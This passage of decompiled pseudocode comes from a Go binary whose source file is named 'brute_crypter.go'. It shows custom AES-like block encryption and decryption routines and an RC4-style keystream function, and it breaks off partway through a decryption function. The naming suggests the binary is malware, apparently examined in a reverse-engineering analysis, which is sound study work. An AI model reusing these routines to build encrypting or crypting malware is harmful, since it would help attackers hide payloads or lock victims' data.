    runtime.panicIndex(result[4], a2, qword_B4FAF8);
  v53 = result[5];
  v54 = *((_BYTE *)off_B4FAF0 + v52);
  if ( qword_B4FAB8 <= v53 )
    runtime.panicIndex(result[5], a2, qword_B4FAB8);
  v55 = *((_BYTE *)off_B4FAB0 + v53);
  v56 = result[6];
  v57 = v54 ^ v55;
  if ( qword_B4FB18 <= v56 )
    runtime.panicIndex(v56, a2, qword_B4FB18);
  v58 = *((_BYTE *)off_B4FB10 + v56);
  v59 = result[7];
  v60 = v57 ^ v58;
  if ( qword_B4FAD8 <= v59 )
    runtime.panicIndex(result[7], a2, qword_B4FAD8);
  BYTE6(v139) = v60 ^ *((_BYTE *)off_B4FAD0 + v59);
  v61 = result[4];
  if ( qword_B4FAD8 <= v61 )
    runtime.panicIndex(result[4], a2, qword_B4FAD8);
  v62 = result[5];
  v63 = *((_BYTE *)off_B4FAD0 + v61);
  if ( qword_B4FAF8 <= v62 )
    runtime.panicIndex(result[5], a2, qword_B4FAF8);
  v64 = *((_BYTE *)off_B4FAF0 + v62);
  v65 = result[6];
  v66 = v63 ^ v64;
  if ( qword_B4FAB8 <= v65 )
    runtime.panicIndex(v65, a2, qword_B4FAB8);
  v67 = *((_BYTE *)off_B4FAB0 + v65);
  v68 = result[7];
  v69 = v66 ^ v67;
  if ( qword_B4FB18 <= v68 )
    runtime.panicIndex(result[7], a2, qword_B4FB18);
  BYTE7(v139) = v69 ^ *((_BYTE *)off_B4FB10 + v68);
  if ( a2 <= 8 )
    runtime.panicIndex(8, a2, 8);
  v70 = result[8];
  if ( qword_B4FB18 <= v70 )
    runtime.panicIndex(result[8], a2, qword_B4FB18);
  v71 = *((_BYTE *)off_B4FB10 + v70);
  if ( a2 <= 9 )
    runtime.panicIndex(9, a2, 9);
  v72 = result[9];
  if ( qword_B4FAD8 <= v72 )
    runtime.panicIndex(result[9], a2, qword_B4FAD8);
  v73 = v71 ^ *((_BYTE *)off_B4FAD0 + v72);
  if ( a2 <= 0xA )
    runtime.panicIndex(10, a2, 10);
  v74 = result[10];
  if ( qword_B4FAF8 <= v74 )
    runtime.panicIndex(result[10], a2, qword_B4FAF8);
  v75 = v73 ^ *((_BYTE *)off_B4FAF0 + v74);
  if ( a2 <= 0xB )
    runtime.panicIndex(11, a2, 11);
  v76 = result[11];
  if ( qword_B4FAB8 <= v76 )
    runtime.panicIndex(result[11], a2, qword_B4FAB8);
  BYTE8(v139) = v75 ^ *((_BYTE *)off_B4FAB0 + v76);
  v77 = result[8];
  if ( qword_B4FAB8 <= v77 )
    runtime.panicIndex(result[8], a2, qword_B4FAB8);
  v78 = result[9];
  v79 = *((_BYTE *)off_B4FAB0 + v77);
  if ( qword_B4FB18 <= v78 )
    runtime.panicIndex(result[9], a2, qword_B4FB18);
  v80 = *((_BYTE *)off_B4FB10 + v78);
  v81 = result[10];
  v82 = v79 ^ v80;
  if ( qword_B4FAD8 <= v81 )
    runtime.panicIndex(v81, a2, qword_B4FAD8);
  v83 = *((_BYTE *)off_B4FAD0 + v81);
  v84 = result[11];
  v85 = v82 ^ v83;
  if ( qword_B4FAF8 <= v84 )
    runtime.panicIndex(result[11], a2, qword_B4FAF8);
  BYTE9(v139) = v85 ^ *((_BYTE *)off_B4FAF0 + v84);
  v86 = result[8];
  if ( qword_B4FAF8 <= v86 )
    runtime.panicIndex(result[8], a2, qword_B4FAF8);
  v87 = result[9];
  v88 = *((_BYTE *)off_B4FAF0 + v86);
  if ( qword_B4FAB8 <= v87 )
    runtime.panicIndex(result[9], a2, qword_B4FAB8);
  v89 = *((_BYTE *)off_B4FAB0 + v87);
  v90 = result[10];
  v91 = v88 ^ v89;
  if ( qword_B4FB18 <= v90 )
    runtime.panicIndex(v90, a2, qword_B4FB18);
  v92 = *((_BYTE *)off_B4FB10 + v90);
  v93 = result[11];
  v94 = v91 ^ v92;
  if ( qword_B4FAD8 <= v93 )
    runtime.panicIndex(result[11], a2, qword_B4FAD8);
  BYTE10(v139) = v94 ^ *((_BYTE *)off_B4FAD0 + v93);
  v95 = result[8];
  if ( qword_B4FAD8 <= v95 )
    runtime.panicIndex(result[8], a2, qword_B4FAD8);
  v96 = result[9];
  v97 = *((_BYTE *)off_B4FAD0 + v95);
  if ( qword_B4FAF8 <= v96 )
    runtime.panicIndex(result[9], a2, qword_B4FAF8);
  v98 = *((_BYTE *)off_B4FAF0 + v96);
  v99 = result[10];
  v100 = v97 ^ v98;
  if ( qword_B4FAB8 <= v99 )
    runtime.panicIndex(v99, a2, qword_B4FAB8);
  v101 = *((_BYTE *)off_B4FAB0 + v99);
  v102 = result[11];
  v103 = v100 ^ v101;
  if ( qword_B4FB18 <= v102 )
    runtime.panicIndex(result[11], a2, qword_B4FB18);
  BYTE11(v139) = v103 ^ *((_BYTE *)off_B4FB10 + v102);
  if ( a2 <= 0xC )
    runtime.panicIndex(12, a2, 12);
  v104 = result[12];
  if ( qword_B4FB18 <= v104 )
    runtime.panicIndex(result[12], a2, qword_B4FB18);
  v105 = *((_BYTE *)off_B4FB10 + v104);
  if ( a2 <= 0xD )
    runtime.panicIndex(13, a2, 13);
  v106 = result[13];
  if ( qword_B4FAD8 <= v106 )
    runtime.panicIndex(result[13], a2, qword_B4FAD8);
  v107 = v105 ^ *((_BYTE *)off_B4FAD0 + v106);
  if ( a2 <= 0xE )
    runtime.panicIndex(14, a2, 14);
  v108 = result[14];
  if ( qword_B4FAF8 <= v108 )
    runtime.panicIndex(result[14], a2, qword_B4FAF8);
  v109 = v107 ^ *((_BYTE *)off_B4FAF0 + v108);
  if ( a2 <= 0xF )
    runtime.panicIndex(15, a2, 15);
  v110 = result[15];
  if ( qword_B4FAB8 <= v110 )
    runtime.panicIndex(result[15], a2, qword_B4FAB8);
  BYTE12(v139) = v109 ^ *((_BYTE *)off_B4FAB0 + v110);
  v111 = result[12];
  if ( qword_B4FAB8 <= v111 )
    runtime.panicIndex(result[12], a2, qword_B4FAB8);
  v112 = result[13];
  v113 = *((_BYTE *)off_B4FAB0 + v111);
  if ( qword_B4FB18 <= v112 )
    runtime.panicIndex(result[13], a2, qword_B4FB18);
  v114 = *((_BYTE *)off_B4FB10 + v112);
  v115 = result[14];
  v116 = v113 ^ v114;
  if ( qword_B4FAD8 <= v115 )
    runtime.panicIndex(v115, a2, qword_B4FAD8);
  v117 = *((_BYTE *)off_B4FAD0 + v115);
  v118 = result[15];
  v119 = v116 ^ v117;
  if ( qword_B4FAF8 <= v118 )
    runtime.panicIndex(result[15], a2, qword_B4FAF8);
  BYTE13(v139) = v119 ^ *((_BYTE *)off_B4FAF0 + v118);
  v120 = result[12];
  if ( qword_B4FAF8 <= v120 )
    runtime.panicIndex(result[12], a2, qword_B4FAF8);
  v121 = result[13];
  v122 = *((_BYTE *)off_B4FAF0 + v120);
  if ( qword_B4FAB8 <= v121 )
    runtime.panicIndex(result[13], a2, qword_B4FAB8);
  v123 = *((_BYTE *)off_B4FAB0 + v121);
  v124 = result[14];
  v125 = v122 ^ v123;
  if ( qword_B4FB18 <= v124 )
    runtime.panicIndex(v124, a2, qword_B4FB18);
  v126 = *((_BYTE *)off_B4FB10 + v124);
  v127 = result[15];
  v128 = v125 ^ v126;
  if ( qword_B4FAD8 <= v127 )
    runtime.panicIndex(result[15], a2, qword_B4FAD8);
  BYTE14(v139) = v128 ^ *((_BYTE *)off_B4FAD0 + v127);
  v129 = result[12];
  if ( qword_B4FAD8 <= v129 )
    runtime.panicIndex(result[12], a2, qword_B4FAD8);
  v130 = result[13];
  v131 = *((_BYTE *)off_B4FAD0 + v129);
  if ( qword_B4FAF8 <= v130 )
    runtime.panicIndex(result[13], a2, qword_B4FAF8);
  v132 = *((_BYTE *)off_B4FAF0 + v130);
  v133 = result[14];
  v134 = v131 ^ v132;
  if ( qword_B4FAB8 <= v133 )
    runtime.panicIndex(v133, a2, qword_B4FAB8);
  v135 = *((_BYTE *)off_B4FAB0 + v133);
  v136 = result[15];
  v137 = v134 ^ v135;
  if ( qword_B4FB18 <= v136 )
    runtime.panicIndex(result[15], a2, qword_B4FB18);
  HIBYTE(v139) = v137 ^ *((_BYTE *)off_B4FB10 + v136);
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    result[i] = *((_BYTE *)&v139 + i);
  }
  return result;
}


/* ---- main.encryptmsg  @ ./brute_crypter.go:433  ---- */
// main.encryptmsg
__int64 __golang main.encryptmsg(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  __int64 i; // rcx
  __int64 j; // rcx
  __int64 v12; // rbx
  __int64 k; // rax
  __int64 m; // rcx
  __int64 v15; // rbx
  unsigned __int64 v16; // rdx
  unsigned __int64 v17; // r8
  __int64 v18; // rdx
  __int64 n; // rbx
  __int64 ii; // rax
  unsigned __int64 v21; // rdx
  __int64 v22; // rbx
  __int64 v23; // rbx
  unsigned __int64 v24; // rcx
  __int64 jj; // rax
  __int64 result; // rax
  unsigned __int64 v27; // rsi
  __int64 v28; // [rsp+0h] [rbp-28h]
  __int128 v29; // [rsp+10h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF
  __int64 v31; // [rsp+30h] [rbp+8h]
  __int64 v32; // [rsp+30h] [rbp+8h]
  unsigned __int64 v33; // [rsp+38h] [rbp+10h]
  unsigned __int64 v34; // [rsp+38h] [rbp+10h]
  __int64 v35; // [rsp+40h] [rbp+18h]
  __int64 v36; // [rsp+48h] [rbp+20h]
  unsigned __int64 v37; // [rsp+50h] [rbp+28h]
  __int64 v38; // [rsp+58h] [rbp+30h]
  __int64 v39; // [rsp+60h] [rbp+38h]
  __int64 v40; // [rsp+60h] [rbp+38h]
  unsigned __int64 v41; // [rsp+68h] [rbp+40h]
  unsigned __int64 v42; // [rsp+68h] [rbp+40h]
  __int64 v43; // [rsp+70h] [rbp+48h]
  __int64 v44; // [rsp+70h] [rbp+48h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v9 + 16) )
  {
    v32 = a1;
    v34 = a2;
    v35 = a3;
    v36 = a4;
    v37 = a5;
    v38 = a6;
    v40 = a7;
    v42 = a8;
    v44 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v32;
    a2 = v34;
    a3 = v35;
    a4 = v36;
    a5 = v37;
    a6 = v38;
    a7 = v40;
    a8 = v42;
    a9 = v44;
  }
  v29 = 0;
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    *((_BYTE *)&v29 + i) = *(_BYTE *)(a1 + i);
  }
  for ( j = 0; j < 16; ++j )
  {
    if ( a5 <= j )
      runtime.panicIndex(j, a2, a5);
    *((_BYTE *)&v29 + j) ^= *(_BYTE *)(a4 + j);
  }
  v43 = a9;
  v41 = a8;
  v39 = a7;
  v33 = a2;
  v31 = a1;
  main.MixInverseColumns((unsigned __int8 *)&v29, 0x10u);
  for ( k = 0; k < 9; k = v28 + 1 )
  {
    for ( m = 0; m < 16; ++m )
    {
      v27 = *((unsigned __int8 *)&v29 + m);
      if ( qword_B4FA18 <= v27 )
        runtime.panicIndex(*((unsigned __int8 *)&v29 + m), v12, qword_B4FA18);
      *((_BYTE *)&v29 + m) = *((_BYTE *)off_B4FA10 + v27);
    }
    v28 = k;
    main.ShiftRowsLeft(&v29, 0x10u);
    main.MixColumns((unsigned __int8 *)&v29, 0x10u);
    main.ShiftRowsRight(&v29, 0x10u);
    v16 = 16 * (v28 + 1);
    if ( v41 < v16 )
      runtime.panicSliceB(16 * (v28 + 1), v15);
    v17 = v41 - v16;
    v18 = v39 + (v16 & ((__int64)(v16 - v43) >> 63));
    for ( n = 0; n < 16; ++n )
    {
      if ( n >= v17 )
        runtime.panicIndex(n, n, v17);
      *((_BYTE *)&v29 + n) ^= *(_BYTE *)(n + v18);
    }
    main.ShiftRowsLeft(&v29, 0x10u);
  }
  for ( ii = 0; ii < 16; ++ii )
  {
    v21 = *((unsigned __int8 *)&v29 + ii);
    if ( qword_B4FA18 <= v21 )
      runtime.panicIndex(*((unsigned __int8 *)&v29 + ii), v12, qword_B4FA18);
    *((_BYTE *)&v29 + ii) = *((_BYTE *)off_B4FA10 + v21);
  }
  main.ShiftRowsLeft(&v29, 0x10u);
  if ( v41 < 0xA0 )
    runtime.panicSliceB(160, v22);
  v23 = v39;
  v24 = v41 - 160;
  for ( jj = 0; jj < 16; ++jj )
  {
    if ( jj >= v24 )
      runtime.panicIndex(jj, v23, v24);
    v23 = *((unsigned __int8 *)&v29 + jj);
    *((_BYTE *)&v29 + jj) = v23 ^ *(_BYTE *)(jj + v39 + (((160 - v43) >> 63) & 0xA0));
  }
  for ( result = 0; result < 16; ++result )
  {
    if ( v33 <= result )
      runtime.panicIndex(result, v23, v33);
    v23 = *((unsigned __int8 *)&v29 + result);
    *(_BYTE *)(v31 + result) = v23;
  }
  return result;
}


/* ---- main.decryptmsg  @ ./brute_crypter.go:459  ---- */
// main.decryptmsg
__int64 __golang main.decryptmsg(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  __int64 i; // rcx
  unsigned __int64 v11; // rcx
  __int64 j; // r8
  __int64 v13; // rbx
  __int64 k; // rax
  unsigned __int64 v15; // rdx
  __int64 m; // rax
  __int64 v17; // rbx
  unsigned __int64 v18; // rdx
  unsigned __int64 v19; // r8
  __int64 v20; // rdx
  __int64 n; // rbx
  __int64 v22; // rbx
  __int64 ii; // rax
  __int64 v24; // rbx
  __int64 jj; // rax
  __int64 result; // rax
  unsigned __int64 v27; // rdx
  __int64 v28; // [rsp+0h] [rbp-20h]
  __int128 v29; // [rsp+8h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+20h] [rbp+0h] BYREF
  __int64 v31; // [rsp+28h] [rbp+8h]
  __int64 v32; // [rsp+28h] [rbp+8h]
  unsigned __int64 v33; // [rsp+30h] [rbp+10h]
  unsigned __int64 v34; // [rsp+30h] [rbp+10h]
  __int64 v35; // [rsp+38h] [rbp+18h]
  __int64 v36; // [rsp+40h] [rbp+20h]
  __int64 v37; // [rsp+40h] [rbp+20h]
  unsigned __int64 v38; // [rsp+48h] [rbp+28h]
  unsigned __int64 v39; // [rsp+48h] [rbp+28h]
  __int64 v40; // [rsp+50h] [rbp+30h]
  __int64 v41; // [rsp+58h] [rbp+38h]
  __int64 v42; // [rsp+58h] [rbp+38h]
  unsigned __int64 v43; // [rsp+60h] [rbp+40h]
  unsigned __int64 v44; // [rsp+60h] [rbp+40h]
  __int64 v45; // [rsp+68h] [rbp+48h]
  __int64 v46; // [rsp+68h] [rbp+48h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v9 + 16) )
  {
    v32 = a1;
    v34 = a2;
    v35 = a3;
    v37 = a4;
    v39 = a5;
    v40 = a6;
    v42 = a7;
    v44 = a8;
    v46 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v32;
    a2 = v34;
    a3 = v35;
    a4 = v37;
    a5 = v39;
    a6 = v40;
    a7 = v42;
    a8 = v44;
    a9 = v46;
  }
  v29 = 0;
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    *((_BYTE *)&v29 + i) = *(_BYTE *)(a1 + i);
  }
  if ( a8 < 0xA0 )
    runtime.panicSliceB(160, a2);
  v11 = a8 - 160;
  for ( j = 0; j < 16; ++j )
  {
    if ( j >= v11 )
      runtime.panicIndex(j, a2, v11);
    *((_BYTE *)&v29 + j) ^= *(_BYTE *)(j + a7 + (((160 - a9) >> 63) & 0xA0));
  }
  v45 = a9;
  v43 = a8;
  v41 = a7;
  v38 = a5;
  v36 = a4;
  v33 = a2;
  v31 = a1;
  main.ShiftRowsRight(&v29, 0x10u);
  for ( k = 0; k < 16; ++k )
  {
    v15 = *((unsigned __int8 *)&v29 + k);
    if ( qword_B4FA98 <= v15 )
      runtime.panicIndex(*((unsigned __int8 *)&v29 + k), v13, qword_B4FA98);
    *((_BYTE *)&v29 + k) = *((_BYTE *)off_B4FA90 + v15);
  }
  for ( m = 8; m >= 0; m = v28 - 1 )
  {
    v28 = m;
    main.ShiftRowsRight(&v29, 0x10u);
    v18 = 16 * (v28 + 1);
    if ( v43 < v18 )
      runtime.panicSliceB(16 * (v28 + 1), v17);
    v19 = v43 - v18;
    v20 = v41 + (v18 & ((__int64)(v18 - v45) >> 63));
    for ( n = 0; n < 16; ++n )
    {
      if ( n >= v19 )
        runtime.panicIndex(n, n, v19);
      *((_BYTE *)&v29 + n) ^= *(_BYTE *)(n + v20);
    }
    main.ShiftRowsLeft(&v29, 0x10u);
    main.MixInverseColumns((unsigned __int8 *)&v29, 0x10u);
    main.ShiftRowsRight(&v29, 0x10u);
    for ( ii = 0; ii < 16; ++ii )
    {
      v27 = *((unsigned __int8 *)&v29 + ii);
      if ( qword_B4FA98 <= v27 )
        runtime.panicIndex(*((unsigned __int8 *)&v29 + ii), v22, qword_B4FA98);
      *((_BYTE *)&v29 + ii) = *((_BYTE *)off_B4FA90 + v27);
    }
  }
  main.MixColumns((unsigned __int8 *)&v29, 0x10u);
  for ( jj = 0; jj < 16; ++jj )
  {
    if ( v38 <= jj )
      runtime.panicIndex(jj, v24, v38);
    v24 = *((unsigned __int8 *)&v29 + jj);
    *((_BYTE *)&v29 + jj) = v24 ^ *(_BYTE *)(jj + v36);
  }
  for ( result = 0; result < 16; ++result )
  {
    if ( v33 <= result )
      runtime.panicIndex(result, v24, v33);
    v24 = *((unsigned __int8 *)&v29 + result);
    *(_BYTE *)(v31 + result) = v24;
  }
  return result;
}


/* ---- main.EncryptVortexMsg  @ ./brute_crypter.go:544  ---- */
// main.EncryptVortexMsg
__int64 __golang main.EncryptVortexMsg(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  __int64 i; // rcx
  unsigned __int8 *v11; // rax
  unsigned __int64 v12; // rbx
  __int64 j; // rdx
  __int64 v14; // rdx
  __int64 k; // rsi
  __int64 v16; // rbx
  unsigned __int64 v17; // rdx
  unsigned __int64 v18; // r8
  __int64 v19; // rdx
  unsigned __int8 *v20; // r9
  __int64 m; // r10
  __int64 n; // rdx
  unsigned __int64 v23; // rdi
  __int64 v24; // rbx
  unsigned __int64 v25; // rcx
  unsigned __int8 *v26; // rbx
  __int64 ii; // rax
  __int64 result; // rax
  unsigned __int64 v29; // r8
  unsigned __int64 v30; // [rsp+0h] [rbp-38h]
  __int64 v31; // [rsp+10h] [rbp-28h]
  __int128 v32; // [rsp+18h] [rbp-20h] BYREF
  unsigned __int8 *v33; // [rsp+28h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+38h] [rbp+0h] BYREF
  __int64 v35; // [rsp+40h] [rbp+8h]
  __int64 v36; // [rsp+40h] [rbp+8h]
  unsigned __int64 v37; // [rsp+48h] [rbp+10h]
  unsigned __int64 v38; // [rsp+48h] [rbp+10h]
  __int64 v39; // [rsp+50h] [rbp+18h]
  __int64 v40; // [rsp+58h] [rbp+20h]
  __int64 v41; // [rsp+58h] [rbp+20h]
  unsigned __int64 v42; // [rsp+60h] [rbp+28h]
  unsigned __int64 v43; // [rsp+60h] [rbp+28h]
  __int64 v44; // [rsp+68h] [rbp+30h]
  __int64 v45; // [rsp+70h] [rbp+38h]
  __int64 v46; // [rsp+70h] [rbp+38h]
  unsigned __int64 v47; // [rsp+78h] [rbp+40h]
  unsigned __int64 v48; // [rsp+78h] [rbp+40h]
  __int64 v49; // [rsp+80h] [rbp+48h]
  __int64 v50; // [rsp+80h] [rbp+48h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v9 + 16) )
  {
    v36 = a1;
    v38 = a2;
    v39 = a3;
    v41 = a4;
    v43 = a5;
    v44 = a6;
    v46 = a7;
    v48 = a8;
    v50 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v36;
    a2 = v38;
    a3 = v39;
    a4 = v41;
    a5 = v43;
    a6 = v44;
    a7 = v46;
    a8 = v48;
    a9 = v50;
  }
  v32 = 0;
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    *((_BYTE *)&v32 + i) = *(_BYTE *)(a1 + i);
  }
  v49 = a9;
  v47 = a8;
  v45 = a7;
  v35 = a1;
  v37 = a2;
  v42 = a5;
  v40 = a4;
  v11 = (unsigned __int8 *)main.EncryptVortexMsg.func1(&v32, 16, 16);
  for ( j = 0; j < 16; ++j )
  {
    if ( v12 <= j )
      runtime.panicIndex(j, v12, v12);
    if ( v42 <= j )
      runtime.panicIndex(j, v12, v42);
    v11[j] ^= *(_BYTE *)(v40 + j);
  }
  v30 = v12;
  v33 = v11;
  v14 = 0;
  while ( v14 < 9 )
  {
    for ( k = 0; k < 16; ++k )
    {
      if ( v12 <= k )
        runtime.panicIndex(k, v12, v12);
      v29 = v11[k];
      if ( qword_B4FA18 <= v29 )
        runtime.panicIndex(v11[k], v12, qword_B4FA18);
      v11[k] = *((_BYTE *)off_B4FA10 + v29);
    }
    v31 = v14;
    main.ShiftRowsLeft(v11, v12);
    main.MixColumns(v33, v30);
    v17 = 16 * (v31 + 1);
    if ( v47 < v17 )
      runtime.panicSliceB(16 * (v31 + 1), v16);
    v18 = v47 - v17;
    v19 = v45 + (v17 & ((__int64)(v17 - v49) >> 63));
    v12 = v30;
    v20 = v33;
    for ( m = 0; m < 16; ++m )
    {
      if ( v30 <= m )
        runtime.panicIndex(m, v30, v30);
      if ( m >= v18 )
        runtime.panicIndex(m, v30, v18);
      v20[m] ^= *(_BYTE *)(m + v19);
    }
    v14 = v31 + 1;
    v11 = v20;
  }
  for ( n = 0; n < 16; ++n )
  {
    if ( v12 <= n )
      runtime.panicIndex(n, v12, v12);
    v23 = v11[n];
    if ( qword_B4FA18 <= v23 )
      runtime.panicIndex(v11[n], v12, qword_B4FA18);
    v11[n] = *((_BYTE *)off_B4FA10 + v23);
  }
  main.ShiftRowsLeft(v11, v12);
  if ( v47 < 0xA0 )
    runtime.panicSliceB(160, v24);
  v25 = v47 - 160;
  v26 = v33;
  for ( ii = 0; ii < 16; ++ii )
  {
    if ( v30 <= ii )
      runtime.panicIndex(ii, v26, v30);
    if ( ii >= v25 )
      runtime.panicIndex(ii, v26, v25);
    v26[ii] ^= *(_BYTE *)(ii + v45 + (((160 - v49) >> 63) & 0xA0));
  }
  for ( result = 0; result < 16; ++result )
  {
    if ( v30 <= result )
      runtime.panicIndex(result, v26, v30);
    if ( v37 <= result )
      runtime.panicIndex(result, v26, v37);
    *(_BYTE *)(v35 + result) = v26[result];
  }
  return result;
}


/* ---- main.EncryptVortexMsg.func1  @ ./brute_crypter.go:550  ---- */
// main.EncryptVortexMsg.func1
__int64 __golang main.EncryptVortexMsg.func1(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rcx
  __int64 i; // rdx
  __int64 v9; // rdx
  unsigned __int64 v10; // rdi
  __int64 v11; // r8
  __int64 v12; // rdi
  __int64 v13; // r9
  __int64 v14; // r10
  unsigned __int64 v15; // rdx
  __int128 v16; // rax
  unsigned __int64 v17; // rax
  __int64 result; // rax
  __int64 v19; // rbx
  __int64 v20; // rsi
  unsigned __int64 v21; // rdi
  __int64 v22; // rsi
  __int64 v23; // r9
  unsigned __int64 v24; // r10
  unsigned __int64 v25; // rdi
  _BYTE v26[264]; // [rsp+28h] [rbp-108h] BYREF
  __int64 v27; // [rsp+138h] [rbp+8h]
  __int64 v28; // [rsp+138h] [rbp+8h]
  __int64 v29; // [rsp+140h] [rbp+10h]
  __int64 v30; // [rsp+140h] [rbp+10h]
  __int64 v31; // [rsp+148h] [rbp+18h]
  __int64 v32; // [rsp+150h] [rbp+20h]
  unsigned __int64 v33; // [rsp+158h] [rbp+28h]
  __int64 v34; // [rsp+160h] [rbp+30h]

  while ( (unsigned __int64)&v26[104] <= *(_QWORD *)(v6 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v31 = a3;
    v32 = a4;
    v33 = a5;
    v34 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v28;
    a2 = v30;
    a3 = v31;
    a4 = v32;
    a5 = v33;
    a6 = v34;
  }
  v7 = a4;
  memset(v26, 0, 256);
  for ( i = 0; i < 256; ++i )
    v26[i] = i;
  v9 = 0;
  v10 = 0;
  while ( v9 < 256 )
  {
    v11 = (unsigned __int8)v26[v9];
    v12 = v11 + v10;
    if ( a5 == 0 )
      runtime.panicdivide(a1);
    v13 = a1;
    v14 = v9;
    v15 = v9 % (__int64)a5;
    if ( v15 >= a5 )
      runtime.panicIndex(v15, a2, a5);
    v16 = *(unsigned __int8 *)(v7 + v15) + v12;
    v17 = v16 - ((v16 + HIBYTE(*((_QWORD *)&v16 + 1))) & 0xFFFFFFFFFFFFFF00LL);
    if ( v17 >= 0x100 )
      runtime.panicIndex(v17, a2, 256);
    v26[v14] = v26[v17];
    v26[v17] = v11;
    v9 = v14 + 1;
    v10 = v17;
    a1 = v13;
  }
  v29 = a2;
  v27 = a1;
  result = runtime.makeslice(&RTYPE_uint8, a2, a2);
  v19 = 0;
  v20 = 0;
  v21 = 0;
  while ( v29 > v19 )
  {
    v22 = v20 - ((((unsigned __int64)((v20 + 1) >> 63) >> 56) + v20 + 1) & 0xFFFFFFFFFFFFFF00LL);
    if ( (unsigned __int64)(v22 + 1) >= 0x100 )
      runtime.panicIndex(v22 + 1, v19, 256);
    v23 = (unsigned __int8)v26[v22 + 1];
    v24 = (__int64)(v23 + v21) % 256;
    if ( v24 >= 0x100 )
      runtime.panicIndex(v24, v19, 256);
    v26[v22 + 1] = v26[v24];
    v26[v24] = v23;
    v25 = (v23 + (unsigned __int8)v26[v22 + 1]) % 256;
    if ( v25 >= 0x100 )
      runtime.panicIndex(v25, v19, 256);
    *(_BYTE *)(result + v19) = *(_BYTE *)(v27 + v19) ^ v26[v25];
    ++v19;
    v20 = v22 + 1;
    v21 = v24;
  }
  return result;
}


/* ---- main.DecryptVortexMsg  @ ./brute_crypter.go:598  ---- */
// main.DecryptVortexMsg
__int64 __golang main.DecryptVortexMsg(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6,
        __int64 a7,
        unsigned __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  __int64 i; // rcx
  unsigned __int64 v11; // rcx
  __int64 j; // r12
  __int64 v13; // rbx
  __int64 k; // rax
  unsigned __int64 v15; // rdx
  __int64 v16; // rdx
  __int64 v17; // r9
  unsigned __int64 v18; // rcx
  __int64 v19; // rax
  unsigned __int64 v20; // rsi
  unsigned __int64 v21; // r8
  __int64 v22; // rsi
  __int64 m; // rbx
  __int64 n; // rax
  __int64 ii; // rax
  int v26; // edx
  __int64 result; // rax
  unsigned __int64 v28; // rbx
  __int64 jj; // rcx
  unsigned __int64 v30; // rdx
  __int64 v31; // [rsp+0h] [rbp-20h]
  __int128 v32; // [rsp+8h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+20h] [rbp+0h] BYREF
  __int64 v34; // [rsp+28h] [rbp+8h]
  __int64 v35; // [rsp+28h] [rbp+8h]
  unsigned __int64 v36; // [rsp+30h] [rbp+10h]
  unsigned __int64 v37; // [rsp+30h] [rbp+10h]
  __int64 v38; // [rsp+38h] [rbp+18h]
  __int64 v39; // [rsp+40h] [rbp+20h]
  __int64 v40; // [rsp+40h] [rbp+20h]
  unsigned __int64 v41; // [rsp+48h] [rbp+28h]
  unsigned __int64 v42; // [rsp+48h] [rbp+28h]
  __int64 v43; // [rsp+50h] [rbp+30h]
  __int64 v44; // [rsp+50h] [rbp+30h]
  __int64 v45; // [rsp+58h] [rbp+38h]
  __int64 v46; // [rsp+58h] [rbp+38h]
  unsigned __int64 v47; // [rsp+60h] [rbp+40h]
  unsigned __int64 v48; // [rsp+60h] [rbp+40h]
  __int64 v49; // [rsp+68h] [rbp+48h]
  __int64 v50; // [rsp+68h] [rbp+48h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v9 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v38 = a3;
    v40 = a4;
    v42 = a5;
    v44 = a6;
    v46 = a7;
    v48 = a8;
    v50 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v38;
    a4 = v40;
    a5 = v42;
    a6 = v44;
    a7 = v46;
    a8 = v48;
    a9 = v50;
  }
  v32 = 0;
  for ( i = 0; i < 16; ++i )
  {
    if ( a2 <= i )
      runtime.panicIndex(i, a2, a2);
    *((_BYTE *)&v32 + i) = *(_BYTE *)(a1 + i);
  }
  if ( a8 < 0xA0 )
    runtime.panicSliceB(160, a2);
  v11 = a8 - 160;
  for ( j = 0; j < 16; ++j )
  {
    if ( j >= v11 )
      runtime.panicIndex(j, a2, v11);
    *((_BYTE *)&v32 + j) ^= *(_BYTE *)(j + a7 + (((160 - a9) >> 63) & 0xA0));
  }
  v36 = a2;
  v34 = a1;
  v45 = a7;
  v49 = a9;
  v47 = a8;
  v43 = a6;
  v41 = a5;
  v39 = a4;
  main.ShiftRowsRight(&v32, 0x10u);
  for ( k = 0; k < 16; ++k )
  {
    v15 = *((unsigned __int8 *)&v32 + k);
